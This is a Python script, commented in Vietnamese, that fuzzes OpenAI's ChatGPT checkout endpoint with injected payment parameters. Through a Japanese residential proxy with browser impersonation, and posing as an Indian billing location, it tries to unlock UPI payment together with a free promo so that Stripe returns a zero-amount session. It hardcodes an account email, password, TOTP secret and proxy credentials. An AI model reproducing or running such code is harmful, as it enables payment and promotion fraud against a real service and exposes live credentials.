"""
test/check_stripe_v5.py — Round 5: Fuzzing OpenAI Backend API

Mục tiêu: Dùng proxy JP/VN (để lấy amount=0), và thử inject các parameter ẩn vào payload
của `/backend-api/payments/checkout` xem OpenAI backend có pass thẳng nó xuống Stripe 
để mở khóa UPI không.
"""
from __future__ import annotations

import asyncio
import sys
import os

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from curl_cffi.requests import AsyncSession
from payment_link import _call_stripe_init_data, _CHECKOUT_URL
from user_agent_profile import CURL_IMPERSONATE_PRIMARY as _IMPERSONATE

EMAIL    = "bistros.align_4a+3n8x2m@icloud.com"
PASSWORD = "Chatgpt3011@"
TOTP_KEY = "OQOFJYSHCGH6ADWBVQDWGE2J7PO4J4TV"

def _build_proxy(raw: str) -> str:
    parts = raw.split(":")
    return f"http://{parts[2]}:{parts[3]}@{parts[0]}:{parts[1]}"

PROXY_JP = _build_proxy("us.cliproxy.io:3010:2tzw1219422-region-JP-sid-UzvP1YGS-t-5:gjdtrgs8")

def _sep(title: str) -> None:
    print(f"\n{'=' * 70}")
    print(f"  {title}")
    print("=" * 70)

async def login_pure(proxy: str) -> str:
    from session_phase import get_session_pure_request
    data = await get_session_pure_request(
        email=EMAIL, password=PASSWORD, secret=TOTP_KEY,
        proxy=proxy, log=print,
    )
    return data.get("accessToken", "")


async def test_fuzz_checkout(access_token: str) -> None:
    _sep("FUZZING /backend-api/payments/checkout")

    # Các key khả nghi có thể điều khiển payment_method_types
    fuzz_variants = [
        {"payment_method_types": ["card", "upi"]},
        {"expected_payment_method_types": ["card", "upi"]},
        {"stripe_payment_method_types": ["card", "upi"]},
        {"payment_methods": ["card", "upi"]},
        {"allowed_payment_methods": ["card", "upi"]},
        {"pm_types": ["card", "upi"]},
        {"automatic_payment_methods": {"enabled": False}},
        {"automatic_payment_method_types": True},
        {"stripe_config": {"payment_method_types": ["upi"]}},
        {"checkout_options": {"payment_method_types": ["upi"]}},
    ]

    proxies = {"http": PROXY_JP, "https": PROXY_JP}

    async with AsyncSession(impersonate=_IMPERSONATE, proxies=proxies) as sess:
        for idx, extra_params in enumerate(fuzz_variants):
            payload = {
                "entry_point": "all_plans_pricing_modal",
                "plan_name": "chatgptplusplan",
                "billing_details": {"country": "IN", "currency": "INR"},
                "checkout_ui_mode": "hosted",
                "promo_campaign": {
                    "promo_campaign_id": "plus-1-month-free",
                    "is_coupon_from_query_param": False,
                },
            }
            # Inject fuzz data
            payload.update(extra_params)
            
            headers = {
                "Authorization": f"Bearer {access_token}",
                "Content-Type": "application/json",
                "Accept": "*/*",
                "Origin": "https://chatgpt.com",
                "Referer": "https://chatgpt.com/?promo_campaign=plus-1-month-free",
                "x-openai-target-path": "/backend-api/payments/checkout",
                "x-openai-target-route": "/backend-api/payments/checkout",
            }
            
            print(f"\n  [Test {idx+1}] Inject: {extra_params}")
            resp = await sess.post(_CHECKOUT_URL, headers=headers, json=payload, timeout=30)
            
            if resp.status_code != 200:
                print(f"    -> HTTP {resp.status_code}: {resp.text[:100]}")
                continue
                
            data = resp.json()
            cs_id = data.get("checkout_session_id")
            pk = data.get("publishable_key")
            
            if not cs_id:
                print(f"    -> No session_id")
                continue
                
            # Verify with Stripe
            init = await _call_stripe_init_data(sess, cs_id, pk)
            pm = init.get("payment_method_types", [])
            amount = (init.get("elements_options") or {}).get("amount")
            
            has_upi = "upi" in pm
            has_promo = amount == 0
            
            marker = ""
            if has_upi and has_promo:
                marker = " 🎯🎯🎯 BINGO! CẢ HAI ĐỀU CÓ!"
            elif has_upi:
                marker = " ✅ UPI"
            elif has_promo:
                marker = " ✅ Promo"
                
            print(f"    -> Result: PM={pm}, amount={amount} {marker}")

async def main():
    _sep("LOGIN — JP proxy")
    try:
        access_token = await login_pure(PROXY_JP)
        print(f"  → token: {access_token[:30]}...")
    except Exception as e:
        print(f"Login fail: {e}")
        access_token = input("> token: ").strip()

    await test_fuzz_checkout(access_token)

if __name__ == "__main__":
    asyncio.run(main())
